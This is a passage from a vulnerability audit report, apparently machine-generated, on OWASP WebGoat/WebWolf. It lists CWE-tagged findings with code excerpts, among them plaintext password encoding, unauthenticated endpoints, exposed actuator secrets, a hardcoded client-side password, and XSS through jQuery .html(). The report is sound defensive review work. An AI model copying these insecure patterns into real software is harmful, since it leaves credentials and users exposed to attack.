- **CWE**: CWE-327
- **Evidence**:
```
@Bean
public NoOpPasswordEncoder passwordEncoder() {
  return (NoOpPasswordEncoder) NoOpPasswordEncoder.getInstance();
}
```
- **Explanation**: Passwords are stored and compared in plaintext. Anyone with access to the user store (or who can read the passwords via other flaws) obtains cleartext credentials, and authentication provides no protection against credential compromise. This is a fundamental cryptographic weakness.

### [HIGH] Unauthenticated access to file upload/request endpoints
- **File**: `src/main/java/org/owasp/webgoat/webwolf/WebSecurityConfig.java:44`
- **CWE**: CWE-284
- **Evidence**:
```
auth.requestMatchers(HttpMethod.POST, "/files", "/requests").permitAll();
```
- **Explanation**: POST requests to `/files` and `/requests` are permitted without authentication. An unauthenticated attacker can submit file uploads and requests, potentially writing files to the server or triggering request processing, leading to unauthorized file creation/upload and resource exhaustion or further exploitation.

### [MEDIUM] Unauthenticated read access to files and file upload pages
- **File**: `src/main/java/org/owasp/webgoat/webwolf/WebSecurityConfig.java:37`
- **CWE**: CWE-284
- **Evidence**:
```
auth.requestMatchers(
        HttpMethod.GET,
        "/fileupload/**",
        "/files/**",
        "/landing/**",
        "/PasswordReset/**")
    .permitAll();
```
- **Explanation**: GET requests to `/files/**` (and the file upload UI) are permitted without authentication. An unauthenticated attacker can browse and download files exposed under `/files/**`, potentially exposing sensitive data, and access the file upload interface.

### [LOW] Logout does not fully invalidate session state
- **File**: `src/main/java/org/owasp/webgoat/webwolf/WebSecurityConfig.java:61`
- **CWE**: CWE-384
- **Evidence**:
```
.logout(logout -> logout.deleteCookies("WEBWOLFSESSION").invalidateHttpSession(true))
```
- **Explanation**: Only the `WEBWOLFSESSION` cookie is deleted and the session is invalidated; other session-related cookies (e.g., OAuth2/OIDC tokens, remember-me cookies) are not cleared, so a logged-out user may retain authenticated state via remaining cookies.

## src/main/java/org/owasp/webgoat/webwolf/user/UserService.java

_No vulnerabilities found._

## src/main/resources/application-webgoat.properties

### [HIGH] Management `env` and `configprops` endpoints exposed with full details
- **File**: `src/main/resources/application-webgoat.properties:82`
- **CWE**: CWE-200 (Exposure of Sensitive Information to an Unauthorized Actor)
- **Evidence**:
```
management.health.db.enabled=true
management.endpoint.health.show-details=always
management.endpoints.web.exposure.include=env, health,configprops
```
- **Explanation**: The `env` and `configprops` endpoints expose the full Spring environment and all configuration properties (including any secrets injected via environment variables, e.g. `WEBGOAT_KEYSTORE_PASSWORD`, OAuth secrets, datasource credentials) to anyone who can reach the management endpoint. Combined with `health.show-details=always`, internal state is disclosed. An unauthenticated attacker on the network can enumerate configuration and secrets.

### [HIGH] Hardcoded default SSL keystore password
- **File**: `src/main/resources/application-webgoat.properties:14`
- **CWE**: CWE-798 (Use of Hard-coded Credentials)
- **Evidence**:
```
server.ssl.key-store-password=${WEBGOAT_KEYSTORE_PASSWORD:password}
```
- **Explanation**: The default keystore password is the well-known literal `password`. If the `WEBGOAT_KEYSTORE_PASSWORD` environment variable is not set, the bundled `goatkeystore.pkcs12` can be decrypted by anyone who knows the default, exposing the private key and enabling impersonation/decryption of TLS traffic.

### [MEDIUM] Stack traces included in error responses
- **File**: `src/main/resources/application-webgoat.properties:1`
- **CWE**: CWE-209 (Generation of Error Message Containing Sensitive Information)
- **Evidence**:
```
spring.web.error.include-stacktrace=always
```
- **Explanation**: Every error response includes full stack traces, revealing internal class names, file paths, framework versions, and potentially sensitive data in exception messages — aiding attackers in crafting further exploits.

### [LOW] OAuth client credentials default to dummy values
- **File**: `src/main/resources/application-webgoat.properties:84-85`
- **CWE**: CWE-798 (Use of Hard-coded Credentials)
- **Evidence**:
```
spring.security.oauth2.client.registration.github.client-id=${WEBGOAT_OAUTH_CLIENTID:dummy}
spring.security.oauth2.client.registration.github.client-secret=${WEBGOAT_OAUTH_CLIENTSECRET:dummy}
```
- **Explanation**: Defaults of `dummy` mean a misconfigured deployment silently runs with placeholder OAuth credentials rather than failing fast, which can mask misconfiguration and cause authentication flows to fail open or be bypassed in downstream logic.

### [LOW] Health endpoint details always shown
- **File**: `src/main/resources/application-webgoat.properties:81`
- **CWE**: CWE-200 (Exposure of Sensitive Information to an Unauthorized Actor)
- **Evidence**:
```
management.health.db.enabled=true
management.endpoint.health.show-details=always
```
- **Explanation**: `show-details=always` exposes database health and internal component details to unauthenticated callers, revealing infrastructure state useful for reconnaissance.

## src/main/resources/lessons/jwt/js/jwt-refresh.js

### [HIGH] Hardcoded credential in client-side JavaScript
- **File**: `src/main/resources/lessons/jwt/js/jwt-refresh.js:10`
- **CWE**: CWE-798
- **Evidence**:
```
data: JSON.stringify({user: user, password: "bm5nhSkxCXZkKRy4"})
```
- **Explanation**: The password is embedded in JavaScript shipped to the browser, so any visitor can read it from the page source or network response and reuse it to authenticate as the hardcoded user. Client-side code must never contain reusable credentials; the secret should be supplied by the user or held server-side.

### [MEDIUM] Authentication tokens stored in localStorage
- **File**: `src/main/resources/lessons/jwt/js/jwt-refresh.js:13`
- **CWE**: CWE-922
- **Evidence**:
```
localStorage.setItem('access_token', response['access_token']);
localStorage.setItem('refresh_token', response['refresh_token']);
```
- **Explanation**: Access and refresh tokens are persisted in `localStorage`, which is readable by any script running on the origin. Any XSS or injected script can exfiltrate both tokens and use them to impersonate the user, including refreshing new access tokens. Tokens should be kept in memory or in an HttpOnly, Secure, SameSite cookie rather than `localStorage`.

## src/main/resources/webgoat/static/js/goatApp/view/LessonContentView.js

### [HIGH] XSS via unsanitized server-returned feedback/output rendered with `.html()`
- **File**: `src/main/resources/webgoat/static/js/goatApp/view/LessonContentView.js:173`
- **CWE**: CWE-79
- **Evidence**:
```
renderFeedback: function (feedback) {
    var s = this.removeSlashesFromJSON(feedback);
    this.$curFeedback.html(polyglot.t(s) || "");
    this.$curFeedback.show(400)
},

renderOutput: function (output) {
    var s = this.removeSlashesFromJSON(output);
    this.$curOutput.html(polyglot.t(s) || "");
    this.$curOutput.show(400)
},
```
- **Explanation**: The `feedback` and `output` values come from the server response (`data.feedback` / `data.output`) and are injected directly into the DOM via `.html()` after only a backslash-stripping transform (`removeSlashesFromJSON`), which does not sanitize markup. If the server reflects attacker-controlled input (e.g., a lesson endpoint echoing a submitted parameter), an attacker can supply `<script>`/`<img onerror=...>` payloads that execute in the page context, enabling session theft, DOM manipulation, or further attacks against the application. The same pattern exists at line 47 (`this.$el.find('.lesson-content').html(this.model.get('content'))`) and line 216 (`.html('test:' + param)`), where model/test content is injected as raw HTML.

### [MEDIUM] XSS via raw HTML injection of lesson content from model
- **File**: `src/main/resources/webgoat/static/js/goatApp/view/LessonContentView.js:47`
- **CWE**: CWE-79
- **Evidence**:
```
render: function () {
    this.$el.find('.lesson-content').html(this.model.get('content'));
```
- **Explanation**: The `content` attribute of the Backbone model is inserted verbatim as HTML. If the content is derived from server data or any attacker-influenced source, embedded markup/scripts execute in the page. There is no sanitization (e.g., DOMPurify) or escaping before insertion.

_No vulnerabilities found._
